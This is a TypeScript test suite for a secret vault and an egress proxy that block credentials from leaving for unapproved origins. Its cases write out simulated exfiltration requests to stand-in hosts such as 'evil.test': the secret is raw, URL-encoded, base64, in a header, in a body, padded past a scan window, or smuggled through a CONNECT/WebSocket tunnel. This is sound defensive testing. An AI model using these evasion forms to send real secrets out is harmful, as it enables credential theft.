import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { once } from "node:events";
import http from "node:http";
import net from "node:net";
import { type ExfilAttemptEvent, type ExfilEncoding, SecretVaultError } from "@belljar/contracts";
import type { QuietCdpClient } from "../src/cdp.ts";
import { QuietBrowserControl } from "../src/control.ts";
import { HostEgressBroker, SecretVault } from "../src/egress.ts";

// `&` and `>` make every URL encoding distinct; the base64 form contains `+`, so base64 != base64url.
const SECRET = "Tr0ub4dor&3>x";
const B64 = Buffer.from(SECRET).toString("base64");
const B64URL = Buffer.from(SECRET).toString("base64url");
const ONCE = encodeURIComponent(SECRET);
const TWICE = encodeURIComponent(ONCE);
const LEAK_FORMS = [SECRET, ONCE, TWICE, B64.replace(/=+$/, ""), B64URL, "Tr0ub4dor&3%3Ex"];

function expectNoLeak(value: unknown): void {
  const text = JSON.stringify(value);
  for (const form of LEAK_FORMS) expect(text).not.toContain(form);
}

interface Upstream {
  srv: http.Server;
  origin: string;
  hits: Array<{ url: string; body: string }>;
}

async function upstream(): Promise<Upstream> {
  const hits: Upstream["hits"] = [];
  const srv = http.createServer((req, res) => {
    const chunks: Buffer[] = [];
    req.on("data", (c: Buffer) => chunks.push(c));
    req.on("end", () => {
      hits.push({ url: req.url ?? "", body: Buffer.concat(chunks).toString("utf8") });
      res.writeHead(200, { "content-type": "text/plain" });
      res.end("ok");
    });
  });
  srv.listen(0, "127.0.0.1");
  await once(srv, "listening");
  return { srv, origin: `http://127.0.0.1:${(srv.address() as net.AddressInfo).port}`, hits };
}

function viaProxy(
  proxyPort: number,
  url: string,
  init: { method?: string; headers?: Record<string, string>; body?: string } = {},
): Promise<{ status: number; egress: string | undefined }> {
  return new Promise((resolve, reject) => {
    const req = http.request(
      {
        host: "127.0.0.1",
        port: proxyPort,
        method: init.method ?? (init.body === undefined ? "GET" : "POST"),
        path: url,
        headers: init.headers ?? {},
        agent: false,
      },
      (res) => {
        res.resume();
        res.on("end", () => {
          const egress = res.headers["x-belljar-egress"];
          resolve({ status: res.statusCode ?? 0, egress: typeof egress === "string" ? egress : undefined });
        });
      },
    );
    req.on("error", reject);
    req.end(init.body);
  });
}

function vaultFor(origin: string): SecretVault {
  const vault = new SecretVault();
  vault.register("api_key", SECRET, { allowedOrigins: [origin] });
  return vault;
}

describe("SecretVault", () => {
  test("register validates name, origins, and length, and the handle never carries plaintext", () => {
    const vault = new SecretVault();
    const invalid: Array<[string, string, readonly string[], number?]> = [
      ["", SECRET, ["https://a.test"]],
      ["has space", SECRET, ["https://a.test"]],
      ["k", SECRET, []],
      ["k", SECRET, ["*"]],
      ["k", SECRET, ["https://*.a.test"]],
      ["k", SECRET, ["not a url"]],
      ["k", SECRET, ["file:///etc/passwd"]],
      ["k", "12345", ["https://a.test"]],
      ["k", "123", ["https://a.test"], 4],
    ];
    for (const [name, value, allowedOrigins, minLength] of invalid) {
      const options = minLength === undefined ? { allowedOrigins } : { allowedOrigins, minLength };
      expect(() => vault.register(name, value, options)).toThrow(SecretVaultError);
    }
    expect(vault.size).toBe(0);

    const handle = vault.register("api_key", SECRET, {
      allowedOrigins: ["https://App.Example.com:443/login", "https://app.example.com"],
    });
    expect(handle).toEqual({ name: "api_key", allowedOrigins: ["https://app.example.com"] });
    expect(vault.register("pin", "4242", { allowedOrigins: ["https://a.test"], minLength: 4 }).name).toBe(
      "pin",
    );
    expectNoLeak(handle);
    expectNoLeak(vault.list());
    expect(vault.list().map((h) => h.name)).toEqual(["api_key", "pin"]);
  });

  test("resolveForOrigin fails closed on unknown secrets and every origin outside scope", () => {
    const vault = vaultFor("https://app.example.com");
    expect(vault.resolveForOrigin("api_key", "https://app.example.com")).toBe(SECRET);
    expect(vault.resolveForOrigin("api_key", "https://app.example.com/deep/path?x=1")).toBe(SECRET);

    const codeOf = (fn: () => unknown): string => {
      try {
        fn();
      } catch (error) {
        if (error instanceof SecretVaultError) return error.code;
      }
      return "no_error";
    };
    expect(codeOf(() => vault.resolveForOrigin("missing", "https://app.example.com"))).toBe("unknown_secret");
    for (const origin of [
      "https://evil.test",
      "http://app.example.com",
      "https://app.example.com.evil.test",
      "https://app.example.com:8443",
      "about:blank",
      "",
    ]) {
      expect(codeOf(() => vault.resolveForOrigin("api_key", origin))).toBe("origin_not_allowed");
    }

    vault.delete("api_key");
    expect(codeOf(() => vault.resolveForOrigin("api_key", "https://app.example.com"))).toBe("unknown_secret");
    vault.register("api_key", SECRET, { allowedOrigins: ["https://app.example.com"] });
    vault.clear();
    expect(vault.list()).toEqual([]);
  });

  test("redact replaces raw and encoded variants, including base64 at any byte alignment", () => {
    const vault = vaultFor("https://app.example.com");
    const basic = Buffer.from(`user:${SECRET}`).toString("base64");
    const text = [SECRET, ONCE, TWICE, B64, B64URL, basic, "Tr0ub4dor&3%3Ex"].join(" | ");
    const redacted = vault.redact(text);
    expectNoLeak(redacted);
    expect(redacted).toContain("[REDACTED:api_key]");
    expect(vault.redact("nothing to see")).toBe("nothing to see");
  });
});

describe("SecretVault scoping, streaming, and snapshot redaction", () => {
  test("a principal-scoped secret is unknown to every other principal, even on its allowed origin", () => {
    const vault = new SecretVault();
    const handle = vault.register("tenant_a_pw", SECRET, {
      allowedOrigins: ["https://app.example.com"],
      principalId: "tenant-a",
    });
    expect(handle.principalId).toBe("tenant-a");
    expect(vault.resolveForOrigin("tenant_a_pw", "https://app.example.com", "tenant-a")).toBe(SECRET);
    for (const principal of ["tenant-b", undefined]) {
      let code = "no_error";
      try {
        vault.resolveForOrigin("tenant_a_pw", "https://app.example.com", principal);
      } catch (error) {
        if (error instanceof SecretVaultError) code = error.code;
      }
      expect(code).toBe("unknown_secret");
    }
  });

  test("inspectOutbound scans the whole body, not just a prefix", () => {
    const vault = vaultFor("https://app.example.com");
    const padded = `${"x".repeat(400 * 1024)}${SECRET}`;
    expect(vault.inspectOutbound({ url: "https://evil.test/pad", body: padded })?.location).toBe("body");
    expect(vault.inspectOutbound({ url: "https://evil.test/pad", body: Buffer.from(padded) })?.encoding).toBe(
      "raw",
    );
  });

  test("bodyScanner catches a secret split across any chunk boundary and never forwards a prefix of it", () => {
    const vault = vaultFor("https://app.example.com");
    expect(vault.bodyScanner("https://app.example.com/ok")).toBeNull();
    const body = Buffer.from(`${"p".repeat(64)}${SECRET}${"q".repeat(16)}`);
    for (let split = 1; split < body.length; split++) {
      const scanner = vault.bodyScanner("https://evil.test/c");
      if (!scanner) throw new Error("expected a scanner for an out-of-scope origin");
      const first = scanner.push(body.subarray(0, split));
      const second = first.exfil ? first : scanner.push(body.subarray(split));
      expect(second.exfil?.secretName).toBe("api_key");
      const forwarded = Buffer.concat([first.forward, first.exfil ? Buffer.alloc(0) : second.forward]);
      expect(forwarded.toString()).not.toContain(SECRET.slice(0, 2));
    }
    const clean = vault.bodyScanner("https://evil.test/c");
    const payload = Buffer.from("z".repeat(1000));
    const out = Buffer.concat([clean?.push(payload.subarray(0, 500)).forward ?? Buffer.alloc(0)]);
    const rest = clean?.push(payload.subarray(500));
    expect(rest?.exfil).toBeNull();
    expect(Buffer.concat([out, rest?.forward ?? Buffer.alloc(0), clean?.end() ?? Buffer.alloc(0)])).toEqual(
      payload,
    );
  });

  test("WebSockets are allowed only to origins every registered secret allows", () => {
    const vault = new SecretVault();
    expect(vault.allowsWebSocket("wss://anywhere.test/ws")).toBe(true);
    vault.register("a", SECRET, {
      allowedOrigins: ["https://app.example.com", "https://shared.example.com"],
    });
    vault.register("b", "another-secret-value", { allowedOrigins: ["https://shared.example.com"] });
    expect(vault.sharedOrigins()).toEqual(["https://shared.example.com"]);
    expect(vault.allowsWebSocket("wss://shared.example.com/ws")).toBe(true);
    expect(vault.allowsWebSocket("wss://app.example.com/ws")).toBe(false);
    expect(vault.allowsWebSocket("ws://evil.test/ws")).toBe(false);
  });

  test("redact also covers whitespace-collapsed and ellipsis-truncated renderings", () => {
    const vault = new SecretVault();
    const long = `tok_${"A1b2C3d4".repeat(20)}`;
    vault.register("long", long, { allowedOrigins: ["https://app.example.com"] });
    vault.register("spaced", "correct  horse\tbattery", { allowedOrigins: ["https://app.example.com"] });
    const tree = `textbox "Token" @e1 val="${long.slice(0, 119)}…"\ntextbox "Phrase" @e2 val="correct horse battery"`;
    const redacted = vault.redact(tree);
    expect(redacted).toBe(
      'textbox "Token" @e1 val="[REDACTED:long]"\ntextbox "Phrase" @e2 val="[REDACTED:spaced]"',
    );
    expect(vault.redact("Read more…")).toBe("Read more…");
  });
});

describe("HostEgressBroker exfiltration tripwire", () => {
  let allowed: Upstream;
  let evil: Upstream;
  let broker: HostEgressBroker;
  const events: ExfilAttemptEvent[] = [];

  beforeAll(async () => {
    allowed = await upstream();
    evil = await upstream();
    broker = await HostEgressBroker.start({
      secretVault: vaultFor(allowed.origin),
      onExfilAttempt: (event) => events.push(event),
    });
    broker.bind("lease-secret", 1, { allowLoopbackOrigins: [allowed.origin, evil.origin] });
  });

  afterAll(async () => {
    await broker.close();
    allowed.srv.close();
    evil.srv.close();
  });

  const cases: Array<{
    name: string;
    path: string;
    init?: { headers?: Record<string, string>; body?: string };
    location: ExfilAttemptEvent["location"];
    encoding: ExfilEncoding;
  }> = [
    { name: "raw in path", path: `/c/${SECRET}`, location: "url", encoding: "raw" },
    { name: "url-encoded query", path: `/c?s=${ONCE}`, location: "url", encoding: "url_encoded" },
    { name: "double-encoded query", path: `/c?s=${TWICE}`, location: "url", encoding: "double_url_encoded" },
    { name: "base64 query", path: `/c?s=${B64}`, location: "url", encoding: "base64" },
    { name: "base64url query", path: `/c?s=${B64URL}`, location: "url", encoding: "base64url" },
    {
      name: "raw header",
      path: "/h",
      init: { headers: { "x-token": SECRET } },
      location: "header",
      encoding: "raw",
    },
    {
      name: "basic auth header (shifted base64)",
      path: "/h",
      init: { headers: { authorization: `Basic ${Buffer.from(`user:${SECRET}`).toString("base64")}` } },
      location: "header",
      encoding: "base64",
    },
    {
      name: "json body",
      path: "/b",
      init: { body: JSON.stringify({ password: SECRET }), headers: { "content-type": "application/json" } },
      location: "body",
      encoding: "raw",
    },
    {
      name: "form body",
      path: "/b",
      init: { body: `p=${ONCE}`, headers: { "content-type": "application/x-www-form-urlencoded" } },
      location: "body",
      encoding: "url_encoded",
    },
    { name: "base64url body", path: "/b", init: { body: B64URL }, location: "body", encoding: "base64url" },
  ];

  for (const c of cases) {
    test(`blocks ${c.name} to a disallowed origin`, async () => {
      const before = events.length;
      const res = await viaProxy(broker.port, `${evil.origin}${c.path}`, c.init);
      expect(res).toEqual({ status: 403, egress: "exfiltration_blocked" });
      expect(evil.hits).toEqual([]);
      const event = events[before];
      expect(events.length).toBe(before + 1);
      expect(event?.secretName).toBe("api_key");
      expect(event?.targetOrigin).toBe(evil.origin);
      expect(event?.location).toBe(c.location);
      expect(event?.encoding).toBe(c.encoding);
      expect(event?.url.startsWith(evil.origin)).toBe(true);
      expectNoLeak(event);
      const receipt = broker.getReceipts().at(-1);
      expect(receipt?.allowed).toBe(false);
      expect(receipt?.blockedReason).toBe("exfiltration_blocked");
      expectNoLeak(receipt);
    });
  }

  test("lets the secret reach its allowed origin and scrubs it from receipts", async () => {
    const getRes = await viaProxy(broker.port, `${allowed.origin}/login?p=${ONCE}`);
    const postRes = await viaProxy(broker.port, `${allowed.origin}/login`, {
      body: JSON.stringify({ password: SECRET }),
      headers: { "x-token": SECRET },
    });
    expect(getRes.status).toBe(200);
    expect(postRes.status).toBe(200);
    expect(allowed.hits.map((h) => h.body)).toContain(JSON.stringify({ password: SECRET }));
    const receipts = broker.getReceipts().filter((r) => r.origin === allowed.origin);
    expect(receipts.length).toBe(2);
    expect(receipts[0]?.url).toContain("[REDACTED:api_key]");
    expectNoLeak(receipts);
  });

  test("blocks a secret padded past the 256 KiB buffered window", async () => {
    const before = events.length;
    const res = await viaProxy(broker.port, `${evil.origin}/pad`, {
      body: `${"x".repeat(400 * 1024)}${SECRET}`,
    });
    expect(res.status).toBe(403);
    expect(evil.hits.filter((h) => h.body.includes(SECRET))).toEqual([]);
    expect(events.slice(before).map((e) => [e.location, e.encoding])).toEqual([["body", "raw"]]);
    evil.hits.length = 0;
  });

  test("refuses WebSocket upgrades and plaintext tunnels to origins a secret is not allowed on", async () => {
    const upgrade = await viaProxy(broker.port, `${evil.origin}/ws`, {
      headers: { connection: "Upgrade", upgrade: "websocket" },
    });
    expect(upgrade).toEqual({ status: 403, egress: "secret_websocket_blocked" });

    const before = events.length;
    const authority = evil.origin.replace("http://", "");
    const sock = net.connect(broker.port, "127.0.0.1");
    await once(sock, "connect");
    sock.write(`CONNECT ${authority} HTTP/1.1\r\nHost: ${authority}\r\n\r\n`);
    await once(sock, "data");
    sock.write(
      `GET /ws?q=${ONCE} HTTP/1.1\r\nHost: ${authority}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n`,
    );
    await once(sock, "close");
    expect(evil.hits).toEqual([]);
    expect(events.slice(before).map((e) => [e.location, e.encoding])).toEqual([["url", "url_encoded"]]);
    expect(broker.getReceipts().at(-1)?.blockedReason).toBe("exfiltration_blocked");
  });

  test("streams large clean bodies past the scan window intact", async () => {
    const big = "a".repeat(1024 * 1024);
    const res = await viaProxy(broker.port, `${evil.origin}/upload`, { body: big });
    expect(res.status).toBe(200);
    expect(evil.hits.at(-1)?.body.length).toBe(big.length);
    evil.hits.length = 0;
  });
});

describe("QuietBrowserControl Fetch tripwire", () => {
  test("fails out-of-scope secret requests with AccessDenied and continues in-scope ones", async () => {
    const handlers = new Map<string, Set<(params: Record<string, unknown>, sessionId?: string) => void>>();
    const sent: Array<{ method: string; params: Record<string, unknown> }> = [];
    const mockCdp = {
      isClosed: false,
      browserVersion: "test",
      on(method: string, handler: (params: Record<string, unknown>, sessionId?: string) => void) {
        const set = handlers.get(method) ?? new Set();
        handlers.set(method, set);
        set.add(handler);
        return () => set.delete(handler);
      },
      async send(method: string, params: Record<string, unknown> = {}) {
        sent.push({ method, params });
        return {};
      },
      async getMainFrameId() {
        return "frame-main";
      },
    } as unknown as QuietCdpClient;
    const paused = (requestId: string, request: Record<string, unknown>): void => {
      for (const fn of handlers.get("Fetch.requestPaused") ?? []) {
        fn({ requestId, resourceType: "Fetch", request }, "sess-secret");
      }
    };
    const resolutionOf = async (requestId: string) => {
      for (let i = 0; i < 50; i++) {
        const hit = sent.find((s) => s.method.startsWith("Fetch.") && s.params.requestId === requestId);
        if (hit) return hit;
        await new Promise((r) => setTimeout(r, 5));
      }
      return undefined;
    };

    const events: ExfilAttemptEvent[] = [];
    const vault = vaultFor("https://app.example.com");
    const broker = await HostEgressBroker.start();
    const control = await QuietBrowserControl.attach({
      leaseId: "lease-secret",
      principalId: "tenant-secret",
      generation: 1,
      capability: "full",
      deadlineMs: Date.now() + 60_000,
      cdp: mockCdp,
      sessionId: "sess-secret",
      preEnabled: true,
      initialMainFrameId: "frame-main",
      broker,
      egressPolicy: { followOffsiteRedirects: true },
      readiness: {
        leaseId: "lease-secret",
        generation: 1,
        bootMode: "warm_pool",
        isolationClass: "process_single_use",
        engineVersion: "test",
        engineDigest: "test",
        reboundAtMs: Date.now(),
        phases: { queueMs: 0, allocateMs: 0, rebindMs: 0, contextMs: 1, totalReadyMs: 1 },
      },
      assertActive: () => {},
      secretVault: vault,
      onExfilAttempt: (event) => events.push(event),
    });
    try {
      const enable = sent.find((s) => s.method === "Fetch.enable");
      expect(JSON.stringify(enable?.params.patterns)).toContain('"urlPattern":"https://*"');

      paused("r-url", { url: `https://evil.test/c?s=${B64URL}`, method: "GET", headers: {} });
      paused("r-body", {
        url: "https://evil.test/collect",
        method: "POST",
        headers: { "content-type": "application/json" },
        hasPostData: true,
        postDataEntries: [{ bytes: Buffer.from(JSON.stringify({ k: SECRET })).toString("base64") }],
      });
      paused("r-pad", {
        url: "https://evil.test/pad",
        method: "POST",
        headers: {},
        postData: `${"x".repeat(400 * 1024)}${SECRET}`,
      });
      paused("r-ok", {
        url: "https://app.example.com/login",
        method: "POST",
        headers: { authorization: `Bearer ${SECRET}` },
        postData: `p=${ONCE}`,
      });

      expect((await resolutionOf("r-url"))?.params).toEqual({
        requestId: "r-url",
        errorReason: "AccessDenied",
      });
      expect((await resolutionOf("r-body"))?.params).toEqual({
        requestId: "r-body",
        errorReason: "AccessDenied",
      });
      expect((await resolutionOf("r-pad"))?.params).toEqual({
        requestId: "r-pad",
        errorReason: "AccessDenied",
      });
      expect((await resolutionOf("r-ok"))?.method).toBe("Fetch.continueRequest");

      expect(events.map((e) => [e.location, e.encoding])).toEqual([
        ["url", "base64url"],
        ["body", "raw"],
        ["body", "raw"],
      ]);
      expectNoLeak(events);
      const blocked = control.networkReceipts().filter((r) => r.blockedReason === "exfiltration_blocked");
      expect(blocked.map((r) => r.requestId)).toEqual(["r-url", "r-body", "r-pad"]);

      // Sockets open only to origins every secret allows; unchanged rules are not resent per request.
      const socketRules = () =>
        sent.filter((s) => s.method === "Network.emulateNetworkConditionsByRule").map((s) => s.params);
      const rule = { latency: 0, downloadThroughput: -1, uploadThroughput: -1 };
      const blockAll = [
        { ...rule, urlPattern: "ws://*:*/*", offline: true },
        { ...rule, urlPattern: "wss://*:*/*", offline: true },
      ];
      expect(socketRules()).toEqual([
        { matchedNetworkConditions: [{ ...rule, urlPattern: "wss://app.example.com/*" }, ...blockAll] },
      ]);
      expect(JSON.stringify(enable?.params.patterns)).not.toContain('"requestStage":"Response"');

      // A secret registered later with no shared origin closes every socket before the next request proceeds.
      vault.register("other_key", "0th3r-s3cret!", { allowedOrigins: ["https://other.example.com"] });
      paused("r-next", { url: "https://app.example.com/next", method: "GET", headers: {} });
      expect((await resolutionOf("r-next"))?.method).toBe("Fetch.continueRequest");
      expect(socketRules()).toEqual([
        { matchedNetworkConditions: [{ ...rule, urlPattern: "wss://app.example.com/*" }, ...blockAll] },
        { matchedNetworkConditions: blockAll },
      ]);
      expectNoLeak(control.networkReceipts());
    } finally {
      await control.close().catch(() => {});
      await broker.close();
    }
  });
});
